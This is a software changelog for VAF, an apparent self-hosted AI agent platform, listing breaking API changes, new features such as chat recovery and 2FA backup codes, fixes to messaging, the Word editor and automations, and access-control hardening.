# Changelog

All notable changes to VAF are documented here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and VAF aims to follow
[Semantic Versioning](https://semver.org/) (`MAJOR.MINOR.PATCH`, with PEP 440
prerelease suffixes such as `a0` / `b1` / `rc1`).

Each released version has a matching git tag `v<version>` and a GitHub Release.
To update an installed VAF, run `vaf update` (on Windows, from the install folder:
`run_vaf.bat update`).

## [Unreleased]

### Breaking changes

- **`status` in `GET /api/inbox` describes the asking account's own WhatsApp and Telegram.** Affected:
  an interface of your own that reads `running` or `configured` there as the state of the whole
  installation. WhatsApp `running` is the asking account's own connection, for an administrator too:
  it was `true` as soon as anybody's ran. Telegram is `false` for an ordinary account that is not on
  the bot itself; an administrator still sees the shared bot. The fields and `protocolVersion` stay.
- **`delete_session` and `DELETE /api/archive/chats/{id}` keep the chat for the time the installation
  sets (30 days unless changed).** Affected: an interface or script of your own that uses one of them
  and promises removal. Send `for_good: true`, or `?for_good=true`. The `delete_session` message now
  also stops what runs in the chat, sub-agents included, whether it deletes or archives. Without
  `"confirmed": true`, a chat whose answer is still pending gets `needsConfirm`.
- **`vaf.open_for_write` saves below `Documents/VAF_Projects` only in ordinary folders.** Affected:
  an application built on VAF that calls it without `expect_folder` or `dir_fd` for a file in a
  project or chat folder that is a link, or behind a link that leads out of a chat's folder. It
  raises `vaf.WriteRefused` there. Pass the real path of your folder instead.
- **A picture given to `CoreAgent.chat_step` by `path` is read only where `read_file` would read it
  for that account, and up to 25 MB.** Affected: an application built on VAF that hands over paths
  outside the account's folders. Such a picture is left out. Pass its bytes in `data` instead.
- **`POST /api/file/save-docx-native` writes over an existing file only with the opened file in the
  model.** Affected: an interface that does not send the model of `GET /api/file/docx-model` back as
  it came. Its save over an existing file now goes to a copy. Keep `source`, `source_revision`, `path`
  and every `id`, and go on with the file named in `path` when the answer says `redirected`. In VAF's
  own web interface, reload the tabs that were open during the update.
- **`CoreAgent.restore_context` reads the stored chat, and `ContextManager.restore_latest`,
  `restore_from_file`, `list_archives` and `archive`, and the class
  `vaf.core.context.ContextSnapshot`, are gone.** Affected: an application built on VAF that uses one
  of the five, or calls `restore_context` on an agent whose chat it does not store (it returns `False`
  there and changes nothing). Save the chat first: what was said since the last save is not in the
  stored chat. Then call `restore_context`, or `load_session_context(session_id, force=True)`. The
  files in `~/.vaf/context_archive` are still written and stay where they are.
- **`POST /api/whatsapp/whitelist/remove` no longer answers 403 for a number another account
  registered.** Affected: an interface or script of your own that reads the 403, or
  `whitelist_count` as the number of all entries. For an ordinary account the answer is now `removed`
  for every number, and the count covers the entries it may see. Read `GET /api/whatsapp/config` to
  see which numbers are left.

- **A settings save stores Telegram or Discord only with a bot token while the bot is not set up.**
  Affected: an interface or script of your own that saves `telegram_config` or `discord_config`
  first and the token in a later save. The block is left out until a token is there, and the save
  still answers success. Send `bot_token` in the same save.
- **A settings save no longer changes `server_mode`.** Affected: an interface or script of your own
  that switches it through `PATCH /api/config` or `save_config`. The key is left out and the save
  still answers success. Run `vaf server provision` on the machine, or see "Locked Settings" in
  `docs/setup/SERVER_MODE.md`.
- **A frame posted to `/api/subagent/stream` or `/api/workflow/update` without a chat, a room or an
  account reaches nobody unless it is about the machine** (`model_state`, `stats`, the model
  download, `maintenance_progress`, `tts_state`). Affected: a program of your own that posts such
  frames. Name the chat in `sessionId`.
- **`tts_state` has no field `text`, and `state_full` always says `idle`.** Affected: an interface of
  your own that reads one of the two. The spoken text is in the chat's own messages, and a turn's
  state is in `status_update` and in `isActive` of `history_update`.
- **A settings save by an ordinary account changes no shared setting, and a save above 4 MB, for an
  ordinary account above 512 KB, is refused.** Affected: an interface or script of your own that
  saves settings such as `default_language`, `theme`, `memory_enabled` or `memory_rag_k` through
  `PATCH /api/config` or `save_config` as an ordinary account. They are left out and the save still
  answers success. Save them as an administrator. `tts_auto_speak` and the account's own switches under Connections are
  saved for that account. An administrator's `tts_auto_speak` is also only their own: it no longer
  changes the value of the other accounts.
- **A sign-in that names no account is refused everywhere.** Affected: a script of your own that
  signs its tokens itself without `user_scope_id` or `username`. With Local Network on the routes
  under `/api` answer 400, and `/ws` always closes with 4001. Sign in through VAF, or make a token for programs in Settings.
  `POST /api/auth/setup-2fa` takes the token of a header only as `Authorization: Bearer <token>`.
- **`tts_auto_speak` in `config_update` and `save_config` is the asking account's own value.** Affected:
  an interface of your own that reads or saves it as one value for the whole installation. Show it as the
  choice of whoever is signed in.
- **Some requests are for administrators only.** Affected: an interface of your own that sends them
  as an ordinary account: `POST /api/tts/install`, `/api/tts/uninstall` and `/api/tts/config`,
  `POST /api/whare_wananga/train/{name}`, and `GET /api/tools/{name}/source` for a custom tool answer
  403; the message `stop_speech` does nothing. Offer these to an administrator only.
- **The routes under `/api/memory/tag-links` list, add and remove the asking account's own links.**
  Affected: an interface of your own that read or changed the links of every account there. Links
  from before the update belong to the machine owner. `vaf.memory.tag_links` takes the account as a further argument.
- **Whoever gets a password from an administrator chooses one of their own at the next sign-in.** This
  applies when an administrator resets a password or creates an account. Affected: a sign-in page of
  your own, and a script that creates an account and signs in as it. `POST /api/auth/verify-2fa` and
  `POST /api/auth/login` then answer 403 with `code: password_change_required` and a `temp_token`.
  Send that token and the new password to `POST /api/auth/choose-password`, which signs the person
  in. `protocolVersion` stays (wire contract `7901927daf7b`).

### Added

- **VAF asks whether paired Veyllo Apps stay connected** when an administrator resets a password or
  2FA, when you change your own password, in `vaf users reset-password` (`--disconnect-apps` and
  `--keep-apps` answer beforehand) and when you set up a new authenticator app. "Keep connected" is
  chosen, for a new authenticator app "Disconnect", because there a device is often lost or replaced.
  Restart a running VAF and reload open tabs.
- For interfaces built on VAF: `GET /api/users` has the field `paired_apps`, and the two resets, the
  sign-out everywhere, `POST /api/auth/change-password` and `POST /api/auth/second-factor/replace` take
  `disconnect_apps` and answer `apps_disconnected`. Without the field the routes behave as before: only
  `POST /api/auth/second-factor/replace` disconnects the apps (wire contract `c436fed28c84`).
- The question before "Sign out everywhere" in the user editor names the account. When a Veyllo App
  cannot be paired because the device list was written by another version of VAF, VAF says so;
  `POST /api/app-link/pairings/current/confirm` then answers `reason: list_format`.
- The security log shows when an administrator changes which tools or workflows an account may use, or
  whether its agent runs tools without asking: who did it, for whom, and the names added and removed.
  Restart a running VAF.
- **A deleted chat can be brought back for 30 days.** You find it under Settings > Persona & Memory >
  Archive > Deleted, or with `vaf session deleted` and `vaf session restore`. Archived chats can go back
  into the list as well. Only you see your deleted chats. An administrator sets the days or switches it
  off under Settings > Advanced. To delete a chat at once, tick "Delete for good now"; its attachments go
  with it, the files the agent made and what it memorised stay. With "Move it to the archive" ticked,
  as preselected, the chat goes to the archive and stays there. An answer that is still being written when
  you delete its chat no longer brings the chat back.
- For interfaces of your own: `GET /api/archive/deleted`, `POST /api/archive/deleted/{entry}/restore`,
  `POST /api/archive/chats/{id}/restore`, `DELETE /api/archive/deleted` and
  `DELETE /api/archive/deleted/{entry}`, and `recoverable_until`, and `error` with `code` when a chat
  cannot go now, in `session_delete_result`. For administrators `GET` and
  `DELETE /api/archive/unreadable`, the number of deleted chats nobody can read and their removal
  (wire contract `235bf1bdab2a`).
- **Backup codes for 2FA.** You get ten when you set it up, or at your next sign-in if you already
  have it, and each one replaces the code from the app once. Settings, Account shows how many are
  left, makes new ones and sets up a new authenticator app. After restoring a backup, make new codes.
- For applications built on VAF: `vaf.document_text` gives the text of a Word or PowerPoint file
  (`docs/EMBEDDING.md`).
- For applications built on VAF: `agent.last_turn.closed_by_tool` says that a tool ended the turn,
  for example with a question to the person.
- The terminal app can stop a reply when it runs its own agent too (`vaf run` without the VAF
  service, or `vaf run --local`): press esc or type `interrupt`. Messages still waiting behind the
  reply are dropped, as with Stop in the browser.
- In the terminal that is connected to the running VAF you can switch the engine, the local model
  and the GPU memory, as in the browser. It asks first when something large has to be
  downloaded, or when replies the local model is writing elsewhere may be cut off, also those of
  automations and sub-agents. Restart VAF once after the update.
- `/context` and `/restore` work in the terminal that is connected to the running VAF. `/context` shows
  how full the context of this chat is, with the messages, the files touched and the goal.
- `/restore` gives the agent the whole stored chat again after its context was shortened, in every
  terminal. What does not fit its context is shortened again. The text of files you named with `@`
  does not come back, and in a terminal that runs its own agent neither do tool results: such a chat
  does not store them.
- For interfaces built on VAF: the message `restore_context` asks for the same and is answered with
  `context_restore`; `context_status` has three new fields, `intent_goal`, `files_touched` and
  `errors` (wire contract `30b9047d3dba`).
- For interfaces built on VAF: `GET /api/system/local-engine` has a new field `running_replies`, the
  number of replies the local model is writing now, automations and sub-agents included, or null when
  they could not be counted. Its `job` names the installer's log file in `log`.
- For applications built on VAF: the workbook functions and `vaf.extract_pdf_markdown` also take a
  file that is already open, for example one from `vaf.walk_allowed` (`docs/EMBEDDING.md`).

- For interfaces built on VAF: every refusal the `/api/whatsapp` routes give, and the waiting and
  error answers of `/api/whatsapp/qr`, carry a `code` and its values next to the English text. A
  request the sign-in turns away before the routes (401, 403) has none. An admin's start or restart
  names the accounts it left out in `refused_accounts` (`docs/integrations/WHATSAPP_INTEGRATION.md`).
- Deleting an account asks whether its data is kept or deleted for good. Kept data is listed below
  the user table, in Settings, Local Network, and can be deleted later; what could not be removed
  yet is named and can be tried again. Also in the terminal: `vaf users delete`, `kept` and
  `delete-kept`. A room somebody else is in stays, a guest from another computer included. The data
  of the owner of the computer is never deleted with an account.
- For interfaces built on VAF: `DELETE /api/users/{id}` takes `data=keep` or `data=delete`. Without
  it the data is kept, and the answer says so. A deletion for good needs the account's name in the
  request as well (`name`). `GET /api/users/ended` and the calls below it list
  kept data, delete it and try again (wire contract `c6dfe0f68c89`). `docs/setup/NETWORK_FEATURES.md`
  says how to ask.
- For applications built on VAF: `vaf.begin_account_end` takes `delete_data`, and
  `vaf.delete_kept_data` deletes kept data later (`docs/EMBEDDING.md`).
- `vaf automation trash` and `vaf automation restore` bring back deleted automations. One deleted in
  the terminal is now in its owner's trash.
- `vaf users tools NAME` shows and changes in a terminal which tools and workflows an account may use.
  It also names the tools, like `ssh`, that an account has only when its list names them.

### Changed

- **Prices and models are up to date (31 December 2026).** Google has switched off
  `gemini-2.5-flash` and `gemini-2.5-pro`. VAF now uses `gemini-3.5-flash-lite` instead of the first
  (same price) and `gemini-3.8-flash` instead of the second (input costs more, output less). If you
  had chosen one of these, or `gpt-5`, `gpt-5-mini`, `gpt-5-nano`, `gpt-5-pro`, `o3` or
  `claude-sonnet-4-5`, VAF changes your setting by itself.
  `gpt-5.6-sol` was listed too cheaply, so its costs were shown too low; from now on they are right.
- VAF knows the real context size of GPT-5.6. If you set `context_compress_tokens` to 0, chats can
  now grow much longer before they are shortened, and OpenAI charges double for input above 272,000
  tokens.
- `Authorization: bearer` works in any spelling of the word.
- VAF's WhatsApp notices and error messages in the web interface now appear in your language.
  Technical details in them stay in English.
- The installer and `vaf update` install the exact package versions each VAF release was tested
  with, for Python and for the web interface, and check every file against its checksum. If one does
  not match, the installer stops and says so. An update downloads and checks its Python packages
  while VAF keeps running; if something is missing or does not match, nothing is changed, and the
  Update and Repair window says why. If an update fails later, the packages of the version before
  come back with it, or VAF names the commands that bring them back. On a Linux without files for
  the desktop window the installer installs the rest, and VAF opens in the browser, or keeps the
  older window that is already installed. On macOS 12 and on Windows with an ARM processor it passes
  over a Python that some packages have no files for, and brings one that fits.
- The packages of the WhatsApp bridge, of the speech container and of the tray icon on Linux come
  from such lists as well. The speech container is built anew once.
- For applications built on VAF: an object passed as `on_token` can carry `clear(keep="")`.
  `Agent.run` calls it when the agent takes a reply back and before the text that follows a tool
  call, so a transcript you store starts again from the answers given so far. Only a `clear` with
  a parameter named `keep` is called; any other stays untouched.
- Documents, reports, workbooks, pictures and downloads that the agent saves into a chat's folder
  need an ordinary folder there, for administrators too. If the folder of a single account or chat below
  `VAF_Projects` is a link, no file is saved behind it, no new chat folder is made in it, and the
  answer says why. A workflow run has no project folder there, and a step that names a file without
  a full path stops with the same answer. Move `VAF_Projects` or the whole Documents folder instead;
  those may be links. This also holds for `write_file` with a full path, for saving in the web
  editors, for new projects of the coder and for `move_file`, which takes nothing out of such a folder
  either. The link itself can be moved.
- The same holds for links you set up yourself below `VAF_Projects`: a project folder that is a link,
  and a link inside a chat's folder that leads out of it, take no documents, downloads, screenshots
  or automation output any more, for administrators too. To save where such a link leads, name that
  folder by its own path.
- `download_file` makes a missing folder once the server has answered, so a download that is refused
  leaves no empty folder. While `download_file`, `ssh` or `ftp` download a file, it is called
  `vaf_...tmp`; a file of your own that ends in `.part` stays as it is.
- `move_file` also makes a missing target folder for a single file. A folder that you may enter but not
  list is refused as source or target; give it read permission. A move to another disk that breaks off
  while it copies, for example because the disk is full, leaves the original whole and no half copy.
  The original is removed only once the copy is complete. What is added to
  the original or changed in it after it was copied stays there, and the answer says so; on
  Windows a folder moved to another drive is removed there as a whole.
- A room's shared folder stays in its place; the files and folders in it can be moved as before.
- A coder run that only returns content answers with its file when that lies in the run's own folder. A
  file written elsewhere is named in the summary, with its text left out.
- `write_file` and `edit_file` keep the permissions of a file they change, for example the execute
  bit of a script.
- Word and PowerPoint files are read in a separate process with a memory and time limit, as Excel
  workbooks already are, and share their queue. A file that needs more is refused with the
  reason, and when the reader is busy you are asked to try again. Long Word documents and large
  tables open several times faster in the editor.
- The agent looks at image files up to 25 MB, the limit for an image attached to a chat. For a
  larger one it says so.
- Documents sent over WhatsApp can have up to 100 MiB. A larger one is refused, and the agent is
  told to send a smaller file or a link.
- A WhatsApp message that waits for your decision keeps its attachment: what you send is the file as
  it was when the draft was written. If the file cannot be kept, there is no draft and the agent is
  told why; the files of all your waiting drafts may take 500 MiB together. A draft with an
  attachment that was already waiting when you installed this version has to be asked for again: it
  says so when you press Send, and nothing is sent.
- VAF says before sending when a file is too large: 50 MB for Telegram, 20 MiB for Discord, 50 MiB of
  attachments for one mail, and for the cloud folder the limit set for the sync. Documents that wait
  for a confirmation from WhatsApp may take 500 MiB together.
- VAF no longer keeps the attachments of a mail that is sent, discarded or undone from this version on.
  Recipients, subject, text and the names of the files stay. Once a day VAF makes the mail database
  smaller when at least 64 MiB in it are unused.
- Deleting a chat discards its messages that still wait for your decision. Archiving it keeps them,
  and the automatic cleanup leaves such a chat alone.
- For interfaces built on VAF: a document in `set_sidebar_documents` may carry an `id`, and one the
  chat already has is kept without sending `data` again. The answers name each document's `id`, and
  `learn_document_start` takes one. `learn_started` and `learn_denied` name it too, and `learn_state` has
  it as `docId` (wire contract `3a608231fa24`). Existing interfaces keep working.
- A file the agent shows from a connected cloud is saved in the chat's attachments folder instead of
  inside the chat's own file, and is checked against the list of known dangerous files first. Like an
  uploaded file, this copy stays in the folder when the chat is deleted. A file over 100 MB is not opened.
- For interfaces built on VAF: `GET /api/file/as-pdf` answers an Office file as PDF
  (wire contract `8ff577b2bdf1`). When the agent opens a document, `sidebar_documents_set` carries
  `data` for that document only. This affects an interface that drew the earlier documents from this
  message: keep what you hold by `id`, or load them from their `path`.
- For applications built on VAF: accounts whose ids begin with the same 8 characters now get separate
  folders. If such accounts already share a folder below `VAF_Projects`, it stays as it is, and the
  log names it when only an administrator can open it. While VAF cannot tell whose folder it is,
  opening it says so (`docs/EMBEDDING.md`).
- For interfaces built on VAF: `PUT /api/users/{id}` takes `expected_tools` and `expected_workflows`,
  the lists a change was made from. When another list is stored by now it answers 409 and changes
  nothing (wire contract `76f8f821e1fb`). Existing interfaces keep working.

### Fixed

- A mail account added again with other server data no longer shows as verified before the new data
  was tested.
- **A chat that is archived a second time keeps its older part in the archive.** This is for chats that
  go on after they were archived, like those of a messenger; the newer part used to replace the older one.
- If your automations, calendar entries, reminders or memories disappeared when you created the first
  account, VAF brings them back at the next start and tells you which automations run again. Nothing
  is sent late. One-time automations whose time has passed, and automations you have created again
  since, come back switched off; overdue reminders are shown as missed.
- Emails from before you created the first account that were still waiting to be sent are not sent.
  They appear on the Mail page as not sent, where you can send them again or discard them; drafts go
  on waiting for you. Those of an email account VAF has no emails of now stay behind, and a
  notification lists them with recipient and subject.
- A calendar change from before you created the first account that was still waiting for Google or
  Microsoft is not sent by itself. Save the event again to send it.
- A WhatsApp or mail contact's chat with the agent continues when the name of this machine's owner
  changes. Before, the contact's next message opened a new chat.
- VAF recognises its own program folder also while one of its files cannot be read.
- A long user name no longer pushes the close button out of the account window or the user editor, and
  on a narrow phone the buttons at the bottom are no longer cut off.
- The agent's Discord tools decide whose Discord it is in the same way as those for WhatsApp and
  Telegram. Restart a running VAF.
- The inbox shows whether your own WhatsApp and Telegram are connected, and says "not connected"
  instead of "stopped" for a channel you do not use. Reload open tabs after the update.
- Two settings saved at the same moment are both kept, also for mail accounts, sender rules, cloud
  storage, GitHub and stored keys. Restart a running VAF.
- After signing out yourself, the sign-in page no longer says that your session ended.
- A sign-in during which the account is reset or changed has to be started again.
- When VAF cannot read its keys for a moment, signing in says so and nobody has to set up 2FA again.
  A sign-in page of your own gets 503 with `code: keys_unavailable`.
- `vaf users reset-password` says when the terminal keeps the old password, and names an account that
  belongs to this machine's owner, or to an administrator, before it accepts a changed record.
  Except for this machine's owner, the person then chooses a password of their own at the next
  sign-in; with `--keep` the one you typed stays.
- On Windows, `vaf` started without any input no longer waits for a password.
- The security log names the owner of the machine by their own name, also when they work without
  signing in. It used to say admin.
- **"Nothing" means nothing in the user manager.** A selection with nothing ticked now allows
  nothing, and Read-only allows no workflows. Accounts saved before the update keep what they have:
  the editor shows when no limit is set, and saving the selection again applies the new meaning.
  For an administrator it says that no limit applies.
- In German, the workflow list in the user manager shows its counts and steps in German.
- **A workflow in the background runs as the person who started it.** With that person's tools and
  role.
- **SSH and FTP under Settings, Connections stay in place.** They no longer disappear for a moment
  for an account that may use them.
- The maximum number of tabs a search opens takes effect. The field stands under "Auto-open links" in
  Settings, Interface, while that is on.
- The tab limit, the tool turn limit and the browser numbers under Advanced can be emptied and typed
  anew. Left empty, the field keeps its value.
- The dialog for tag links on the Memory page stays inside the window with many links, says why a
  link was refused, and no longer loads the links again and again while it is open.
- Creating the first administrator account no longer hides what you did before it: automations keep
  running, and calendar, reminders, memories, paired devices, your profile and the WhatsApp link stay.
  The set-up suggests the name your agent has already, and the user name "Local Admin" is reserved.
  Other interfaces ask for that name with `GET /api/auth/needs-setup?present_name=true`
  (wire contract `fde2e2913a79`).
- When the administrator is not called "admin", the agent on Discord knows their profile, their time
  zone and their Front Office rules, and the Discord chats from before are all in one list. If your
  administrator account got its present name with an earlier version and you use Discord, check your
  profile and your Front Office rules in Settings: Discord reads those now, not what was saved under
  "admin" before.
- Chats from before the first admin account was created are in the list again after the next start,
  archived ones too. When an administrator deletes somebody's chat and keeps a copy, the copy is in
  that person's archive. A chat file copied or renamed by hand is no longer opened under the other
  chat's name.
- While VAF's database is not running, other devices on your network no longer wait several seconds for
  every single request on Windows.
- **The librarian looks where it was asked to with OpenAI, DeepSeek, OpenRouter and Veyllo.** They
  send a tool call in pieces. The librarian ran each piece as a call of its own, so the tool never got
  the file or folder the model had named.
- The librarian's report no longer ends in `{"finish_reason": "stop"}`, and a provider's error is
  reported as an error, not as what the librarian found. When its answer stops in the middle of a
  tool call, that tool does not run and the model is asked to call it again. In the chat this now
  holds for Anthropic's models too.
- **Tools work with Google's current models.** Several tool calls in one answer no longer get mixed
  up, and VAF returns the signature Google requires.
- The coding agent works with Claude Opus 4.8 again.
- If you enter `gpt-5.5-pro`, `gpt-5.4-pro` or `gpt-5.2-pro` by hand, VAF now counts their full price
  toward your spending limit. Until now it counted about half.
- WhatsApp setup, Re-link and Disconnect now say when something did not work, and why. The setup no
  longer offers to remove a login that was just linked, and it names the linked number again.
- A message no longer goes missing from a chat when several arrive at the same moment in an account
  that had none before.
- `vaf update` no longer prints npm's raw output when the WhatsApp packages cannot be installed. It
  gives the reason in one warning and names the log with the details.
- WhatsApp status, chat list and sending also work when an account's name is stored in two spellings
  and several accounts use WhatsApp. Linking again and disconnecting act on the login in use instead
  of starting a second one.
- WhatsApp: notes, reminders and results for you go only to the number you registered as yours.
  Without a registered number you get a notification in the web UI. If you read them in the linked
  phone's own chat, register the number you chat from once, under Settings, Connections, WhatsApp.
- When WhatsApp is stopped, not connected or does not confirm a message, you get a notification in the
  web UI for a reminder or result. If WhatsApp delivers it late, you see it twice.
- A WhatsApp message that VAF reported as not sent is never sent later, for example when WhatsApp
  starts again.
- The notification "Message sent via WhatsApp" appears only for a message that was sent. When nobody
  confirmed it, the notification says so.
- A reminder waiting for WhatsApp no longer holds up the reminders of other accounts.
- A WhatsApp number registered for an account counts for that account alone. If the agent no longer
  knows your number, register it again under Settings, Connections, WhatsApp.
- The WhatsApp settings open, and WhatsApp keeps working, when the list of registered numbers in the
  configuration is damaged. Register your number again then.
- On Linux, WhatsApp no longer runs twice for one account when a second login folder has the
  account's name in other letter case.
- A settings page left open no longer brings back a Telegram or Discord bot you disconnected. Adding a
  relay contact while no Telegram bot is set up is refused.
- A change VAF makes itself while you save the settings is no longer lost.
- A new Discord admin is in the security log whichever way the settings were saved.
- When you add your first Veyllo key in the settings and chose no speech recognition yet, Veyllo's is
  used from then on. Before, that choice was lost again in the same save. What you choose in that save
  yourself still counts.
- In server mode, a save in the settings window can no longer switch the network off.
- WhatsApp messages from a person's earlier IDs stay in that person's chat when your account becomes
  an admin. A chat you then assign to a number counts for your own account too.
- The buttons, hints and messages of the workspace window, the document viewer and the file viewers
  and editors are in your language. Many were in English in every language.
- When a file cannot be loaded or saved because VAF does not answer, the message is in your
  language too.
- In the dark theme the space around a page is dark in the document viewer, the Word editor and the
  document editor, and so is the space around a picture. The pages stay white.
- On a phone or tablet the buttons of the workspace window and of the document editors are large
  enough for a finger. On a phone the format tools are one row you can scroll sideways, and Save,
  Print and PDF stay in view.
- When an automation hands work to a coding, research, file or document agent, you now get the result
  when it is ready, and a failure with its reason, also when a restart of VAF cut the work off.
- A running automation no longer stops VAF from asking you for confirmation elsewhere.
- An automation is switched off when its file names another account, for example after a restored
  backup. The list in the settings and `vaf automation list` say so and how to switch it on.
- Results of helpers that finished before a restart are delivered afterwards, for up to seven days.
- A room message that arrives while the automation it starts is still running is handled right after
  that run.
- An unreadable room no longer keeps automations in other rooms from starting.
- Long automation results arrive in full.
- The agent sees when a daily automation failed today.
- When a long Telegram message with a file breaks off, VAF tells you up to where it arrived, and the
  chat history holds only what arrived. A large file after a long text no longer runs into the time
  limit of 120 seconds.
- For applications built on VAF: `PartlySent` has two new fields, `arrived` and `unclear`
  (`docs/EMBEDDING.md`).
- After an update that failed its last check, the version before runs again. Until now the new one
  could go on running over the old files. `vaf update --recover` restarts a VAF that is running.
- With `memory_compaction_interval` set to `0` the context gauge gets its figures too.
- A reply the agent took back and tried again is no longer kept in a terminal chat or delivered
  with an automation's result. What it wrote before a tool call stays in both.
- For applications built on VAF: when the last answer of a turn is empty, `Agent.run` no longer
  returns a reply the agent took back or the text before a tool call instead.
- The exchange rate example the agent learns from when it builds its own tools names a service that
  answers again: the daily rates of the European Central Bank (Frankfurter), which VAF uses already.
- Choosing another local model takes effect with the next message. Before, VAF loaded the old one
  again with that message and kept using it until VAF was restarted. If an automation or another
  reply is still running on the old model, the change waits until it is done.
- After a switch of the engine with `vaf engine` in a terminal, the running VAF treats the new
  engine's model as what it is from the next message on. Before, it kept handling a Qwen model as
  the Gemma model it replaced until it was restarted.
- The model list of `vaf settings` marks only the model file you have set as active.
- A local model is always looked for in VAF's models folder. If you wrote a full Windows path into
  `model` by hand, move the file into that folder.
- Attaching a second file to a chat no longer breaks the first one: afterwards the agent could not
  read a Word or PowerPoint file attached before it, or a report it had opened there itself.
- A second administrator can have the agent learn an attached document that lies outside their own
  project folder.
- The terminal that is connected to the running VAF now shows a reply that was already being written
  when you open its chat, and tells you when VAF starts and finishes setting up vLLM or migrating the
  memory database. There, after `clear` and in a new chat, the context display no longer keeps the
  old chat's value. The command palette (ctrl+p) fits a narrow window.
- After a lost connection that terminal also shows the answer to a question that was still waiting.
- `/restore` brings back only the messages of the chat you are in.
- A text that ends in a backslash, such as a Windows folder, is shown right in the terminal app.
- On Windows a file is no longer refused now and then with "the workbook reader could not start
  here" while the computer is busy.
- A question VAF asked you stays open until you answer it: a prompt that an automation or a thinking
  run sends itself, for example with `vaf prompt`, no longer counts as your answer.
- VAF releases the memory of finished automations and thinking runs that run in the background with an
  API provider.
- For applications built on VAF: an agent built with `run_kind="automation"` asks nobody and needs no
  plan, also without `VAF_NONINTERACTIVE`. In a program that an automation of VAF started, no agent
  needs a plan or uses the store of open questions, also with `VAF_NONINTERACTIVE=0`; a confirmation
  responder you registered is still asked there for an agent built with `run_kind="chat"`, and for no
  other. In a program that an automation or a thinking run started, no prompt counts as the user's
  answer, also with `run_kind="chat"`. A password in a background run's own prompt is hidden in its
  events, like one a person typed.
- PowerPoint files can now be read: `read_file` and the librarian show the text of a `.pptx`
  instead of an error.
- In the terminal with its own agent (`vaf run` without the VAF service, or `vaf run --local`) a switch
  of the provider, the model or the engine is no longer refused at random with "not while a turn is
  running" although no reply was being written. While one is being written, the terminal says so and
  that esc stops it, and right after the start it says that it is still starting. There the context
  display now always gets its figures at the start.
- There a message or a command is said to be "queued, runs after the current turn" only when a reply
  is being written or a message waits before it, and behind a switch "queued, runs after the switch".
  `/clear` speaks of a discarded reply only when there is one. Before, it could also hide the reply
  to your next message.
- A file path that cannot exist because it holds a null byte is refused as an invalid path on every
  system.
- On Windows with Python 3.10 and 3.11, `vaf server ui try` starts no other program while it serves.
- When a file could not be sent to your messenger, VAF tells you there, and the agent no longer
  reports it as sent. This also holds for automations. A file that may have arrived is not sent a
  second time.
- A long answer or automation result arrives whole on Telegram, in several parts if need be.
- A message to the Veyllo App arrives even when its file is too large.
- What the agent learns from a chat's attachments at the request of the Veyllo App's agent is marked
  as such.
- When learning a document breaks off, the message names the right batch and what is already learned.
- The workspace window says why a file could not be uploaded, or a file, folder or workspace could not
  be renamed or deleted. Before, nothing happened on screen.
- Word editor: text in tables is readable in the dark design, the buttons and hints are in your
  language, and on a phone the whole page fits the screen; a button switches to the original size.
- Word editor: saving changes only what you edited. Page numbers, links, headers and footers, comments,
  tracked changes, styles and numbering stay, and the file is saved in place instead of as a copy. If
  you delete something that holds more than the editor shows, such as a footnote, the save goes to a
  copy and the editor says why. After this update, reload the browser tabs that were still open.
- Word editor: documents with an alignment as LibreOffice writes it open. Before, the editor said
  that the file cannot be read here. The same goes for other values the reader did not know. Text that
  runs from right to left is shown on its own side.
- Word editor: merged table cells stay merged when you save, and their text appears once, also when the
  agent reads the document. A cell with several paragraphs keeps them.
- Word editor: documents that use their own paragraph styles can be saved.
- Word editor: when the agent rewrites text in a table of the open document, the change arrives. Before,
  it reported the change and nothing happened. Bold and italic words beside its change stay as they are.
- Word editor: ordinary paragraphs can be selected and edited again, also one that runs over two pages.
  Editing a paragraph or heading keeps the bold or italic words in it, also after several changes at
  once, and no longer writes text twice. The box shows the whole heading, not only its first words.
- Word editor: saving a document with pictures no longer writes the words beside a picture, or the name
  of its file, once more below it.
- A save that failed is now said in every editor, also while another notice about the file is showing.
- Attachments of a chat stay complete after the page is reloaded: adding a file no longer empties the
  earlier ones, and removing one no longer removes the others. Two files of the same name are no longer
  mixed up, also when one of them is opened from the workspace, and learning one no longer marks both.
  A document removed while the connection is down stays removed.
- A PDF, Word, PowerPoint or OpenDocument attachment shows its pages again after the page is reloaded
  or the chat is opened on another device. Before, only its text was shown. A report or a file from a
  connected cloud that was opened before this version may still show its text until it is opened again;
  remove the cloud file from the list first.
- A workspace file that changed on disk is shown with its new content when you open it again. The browser
  could show it as it was before, and the agent then got the old content too.
- When a document cannot be learned, or is learned already, a short notice says so after the click
  on its learn button.
- The learn button of a document shows when the learning is finished. Before, it kept turning until the
  page was reloaded.
- A save that is answered after another file was opened no longer shows its message there and no longer
  changes that file.
- The agent reads the text of an attached OpenDocument file (`.odt`, `.ods`, `.odp`) from its
  converted form, and says so when it could not be converted.
- Workflows and skills with a name in Chinese, Arabic, Cyrillic or another script each get an ID of
  their own, and umlauts are kept as ae, oe, ue. A name that starts with a digit works too.
- Notes and to-dos saved without an account now appear in the calendar of the machine's owner,
  including those already stored.
- A file of notes or to-dos that cannot be read is no longer overwritten. When a note or to-do
  cannot be loaded or saved, the calendar says so and keeps what you typed.
- For interfaces built on VAF: `create_automation_note` and `create_automation_todo` take a `client_id`,
  a UUID you make up, and their answers give it back. A new code, `old_copy_left`, says that an old copy
  of the notes or to-dos could not be removed and nothing was changed (wire contract `86c6b3e1765d`).
- A new workflow named like one that comes with VAF gets an ID of its own and no longer replaces it.
  To replace it, type its ID.
- For applications built on VAF: an agent's own listener also hears a workflow's timeout warning.
- A trusted source such as `web.de` is stored under its real name. Sites added before the update may
  be stored without their first letters: remove such an entry and add it again.
- Two workflows that run at the same time each show their own output until the end.
- On Windows, two messages the agent sends to the same chat within the same moment both stay in the
  stored chat history. The second one could replace the first there; both were always sent.
- Deleting a sandbox environment can be tried again when Docker had removed its container and kept
  its volume. Before, the second try said that there is no such environment.
- Every messenger and mail chat now has its own folder. Chats you already have keep theirs.
- The account window in the settings shows the tools and workflows the person may really use, instead
  of sample entries.
- Thinking runs without a messenger now read the browser's default chat.
- A running helper agent can still be stopped by its owner after its chat was deleted.
- Learned word suggestions are saved again after a failed write, and passwords in more forms of a
  command are hidden.

### Security

- With Local Network off, `/ws` refuses a sign-in whose second factor is not finished.
- **An account's limits hold while the database cannot be asked.** When VAF cannot read what an
  account may use, for example while its database is starting, that account's tools and workflows do
  not run until it can. The owner of the machine and administrators are not affected.
- A messenger draft that waits for your Send leaves only while your account may use that tool.
  Otherwise nothing is sent and the draft keeps waiting.
- The learn button of a document asks whether your account may use the tool that learns documents,
  and says so when it may not.
